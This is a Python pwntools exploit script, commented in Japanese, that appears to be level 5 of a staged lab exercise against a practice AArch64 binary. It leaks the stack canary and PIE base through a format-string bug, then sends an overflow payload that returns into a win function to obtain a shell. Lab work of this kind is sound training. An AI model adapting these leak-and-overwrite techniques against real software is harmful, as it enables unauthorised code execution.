"""書式文字列で canary と PIE を漏らして陥落（Lv5）。"""

from .common import *

from . import marker as stage_marker

MAX_ATTEMPTS = 30


def main() -> bool:
    """書式文字列で canary と PIE を漏らし、ret2win でシェルを取る。"""
    elf = ELF(binary("hello_aarch64_fmt"), checksec=False)
    win_off = elf.symbols["gadget_exec_cmd_lv5"]

    for attempt in range(1, MAX_ATTEMPTS + 1):
        io = process(binary("hello_aarch64_fmt"))
        try:
            canary, ret = leak_fmt(io)          # 同じプロセスから漏らす
            if canary is None:
                continue
            pie = pie_from_ret(elf, ret)
            win = pie + win_off
            payload = b"A" * 256 + p64(canary) + p64(0) + p64(win)
            if not clean(payload[256:]):
                log.info(f"attempt {attempt}: 空白バイト混入、プロセスごとやり直し")
                continue
            log.success(f"canary={canary:#x} pie={pie:#x} win={win:#x} (attempt {attempt})")
            io.sendline(payload)
            io.shutdown("send")
            out = io.recvall(timeout=5).decode(errors="replace")
            print(out[-OUT_TAIL:])
            return stage_marker(5) in out
        finally:
            io.close()
    log.failure(f"{MAX_ATTEMPTS} 回試しても空白バイトを避けられなかった")
    return False


def run() -> bool:
    """段階を実行して成否を返す。"""
    return main()
